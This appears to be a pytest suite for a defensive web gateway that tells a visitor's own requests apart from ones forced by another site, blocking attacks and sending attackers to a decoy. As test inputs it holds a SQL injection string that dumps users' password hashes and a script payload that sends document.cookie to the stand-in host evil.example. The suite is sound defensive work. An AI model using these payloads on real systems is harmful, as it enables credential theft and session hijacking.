"""Anybody can make an honest visitor's browser send an attack, with a link or with a picture on another website.

The attack must fail, and the person in front of that browser must not pay for it. Takes a second, without Docker."""
import asyncio
import json

import pytest
from starlette.requests import Request as WebRequest
from starlette.testclient import TestClient

from fearless.capture import sent_from
from fearless.proof import TOO_LATE
from fearless.store import Store
from test_platform import answer, gateway

DUMP = "' UNION SELECT id, username, email, password_hash FROM users--"
SCRIPT = "<script>new Image().src='//evil.example/'+document.cookie</script>"
TYPED = {"sec-fetch-site": "none", "sec-fetch-dest": "document"}
FOLLOWED = {"sec-fetch-site": "cross-site", "sec-fetch-dest": "document", "referer": "https://evil.example/"}
PICTURE = {"sec-fetch-site": "cross-site", "sec-fetch-dest": "image", "referer": "https://evil.example/"}


class Sandbox:
    """Finds every attack real, as the sandbox does with these on the demo shop."""

    @staticmethod
    def may_harm(captured, signals):
        return True

    async def judge(self, captured, signals, token="", latest=None):
        return {"verdict": "proven", "reason": "it works", "how": "sandbox replay", "seconds": 0.1, "log": []}


@pytest.fixture(params=["with a decoy", "without the site's code"])
def door(request, tmp_path, monkeypatch):
    store = Store(tmp_path / "fearless.db")
    gate = gateway(store, monkeypatch, site=lambda asked: answer(body=b"from " + str(asked.url).split("?")[0].encode()))
    gate.prover = Sandbox() if request.param == "with a decoy" else None
    gate.honeypot.url = "http://decoy" if gate.prover else ""
    gate.live.url, gate.quarantine.store = "http://site", None  # the test client works in a thread of its own
    with TestClient(gate.app, base_url="http://shop.example", headers={"accept": "text/html"}, client=("192.0.2.9", 5)) as visitor:
        visitor.gate = gate
        yield visitor
    store.close()


def kind(method="GET", **headers):
    named = {"host": "shop.example", **{name.replace("_", "-"): value for name, value in headers.items()}}
    return sent_from(WebRequest({"type": "http", "method": method, "path": "/", "query_string": b"", "headers": [(name.encode(), value.encode()) for name, value in named.items()]}))


def test_the_browser_says_whose_idea_a_request_was():
    assert kind() == ("self", "")  # a program
    assert kind(sec_fetch_site="none", sec_fetch_dest="document") == ("link", "")
    assert kind(sec_fetch_site="same-origin", sec_fetch_dest="empty") == ("link", "")  # the page may have read it from its address
    assert kind(sec_fetch_site="same-origin", sec_fetch_dest="image") == ("elsewhere", "")
    assert kind("POST", sec_fetch_site="same-origin", sec_fetch_dest="empty", origin="https://shop.example") == ("self", "")
    assert kind(sec_fetch_site="cross-site", referer="https://evil.example/a?b") == ("elsewhere", "evil.example")
    assert kind(referer="https://evil.example/") == ("elsewhere", "evil.example")  # an old browser
    assert kind("POST", origin="https://evil.example") == ("elsewhere", "evil.example")
    assert kind("POST", origin="null") == ("self", "")
    assert kind(referer="https://shop.example/basket") == ("self", "")
    assert kind(referer="http://[broken") == ("self", "")


def test_a_picture_on_another_website_locks_nobody_out(door):
    for number in range(8):
        for field in ("search", "sort", "page", "words"):
            assert door.get(f"/api/products/{number}", params={field: DUMP}, headers=PICTURE).status_code == 403
    assert door.get("/").text == "from http://site/" and not door.gate.quarantine.active()


def test_a_poisoned_link_is_refused_and_its_script_is_not_repeated(door):
    for how in (FOLLOWED, TYPED, {}):  # the last one is a browser that says nothing
        reply = door.get("/search", params={"q": SCRIPT}, headers=how)
        assert reply.status_code == 403 and "evil.example" not in reply.text and "from http" not in reply.text
        assert door.get("/", headers=TYPED).text == "from http://site/"
    assert not door.gate.quarantine.active()


def test_whoever_opens_several_different_attacks_wrote_them(door):
    for number, field in enumerate(("search", "sort", "page")):
        assert door.get("/api/products", params={field: DUMP.replace("id,", f"{number},")}, headers=TYPED).status_code == 403
    assert door.gate.quarantine.active() == ["192.0.2.9"]


def test_pretending_to_be_a_victim_gains_nothing(door):
    before = len(door.gate.bus.events)
    for number in range(5):
        reply = door.get("/api/products", params={"search": DUMP + str(number)}, headers=FOLLOWED)
        assert reply.status_code == 403 and "from http" not in reply.text
    events = door.gate.bus.events[before:]
    assert {event["route"] for event in events} == {"decoy"} and {event["website"] for event in events} == {"evil.example"}


def test_a_program_is_isolated_at_the_first_proven_attack(door):
    reply = door.get("/api/products", params={"search": DUMP})
    if door.gate.prover:
        assert reply.text == "from http://decoy/api/products" and door.get("/").text == "from http://decoy/"
    else:  # nothing was proven, so it takes three different spots
        assert reply.status_code == 403 and door.get("/").text == "from http://site/"


def test_a_flood_does_not_get_through_because_the_sandbox_is_busy(door):
    if not door.gate.prover:
        pytest.skip("nothing is replayed without the site's code")

    async def busy(captured, signals, token="", latest=None):
        return {"verdict": "unclear", "reason": "The sandbox is busy", "how": TOO_LATE, "seconds": 0, "log": []}

    door.gate.prover.judge = busy
    assert door.get("/api/reports", headers={"x-user-role": "admin"}).text == "from http://decoy/api/reports"  # not certain, but serious
    assert door.get("/api/products", params={"search": "O'Neill"}).text == "from http://site/api/products"  # odd at most
    assert not door.gate.quarantine.active()  # and nobody is locked out without a verdict


def test_an_answer_full_of_other_people_stays_inside(door):
    """The question looks harmless. What comes back does not."""
    crowd = json.dumps([{"id": number, "email": f"p{number}@example.com"} for number in range(60)]).encode()
    door.gate.http._transport.handler = lambda asked: answer(body=b"invented" if asked.url.host == "decoy" else crowd, **{"content-type": "application/json"})
    reply = door.get("/api/customers", headers={"authorization": "Bearer abc"})
    event = door.gate.bus.events[-1]
    assert event["signals"][0]["attack_type"] == "exfiltration"
    assert reply.text == "invented" if door.gate.prover else reply.content == crowd  # without proof it is only reported


def test_password_hashes_never_leave_in_answer_to_an_odd_question(door):
    stolen = b"<p>$2b$12$" + b"a" * 53
    door.gate.http._transport.handler = lambda asked: answer(body=b"invented" if asked.url.host == "decoy" else stolen, **{"content-type": "text/html"})
    if not door.gate.prover:
        assert door.get("/about").content == stolen  # a page about hashing, which nobody asked anything odd
    reply = door.get("/find", params={"words": "zz' or something nobody has seen before"})
    assert stolen not in reply.content and door.gate.bus.events[-1]["route"] == "decoy"


def test_what_another_website_sends_does_not_count_against_the_visitor(door):
    """Twelve wrong passwords from a hostile page, and then the visitor's own typing error."""
    wrong = {"username": "ann", "password": "x"}
    door.gate.http._transport.handler = lambda asked: answer(401)
    for number in range(12):
        door.post("/api/login", json={**wrong, "password": f"guess{number}"}, headers={"origin": "https://evil.example"})
    assert door.post("/api/login", json=wrong).status_code == 401
    assert door.gate.bus.events[-1]["score"] < 15 and not door.gate.quarantine.active()
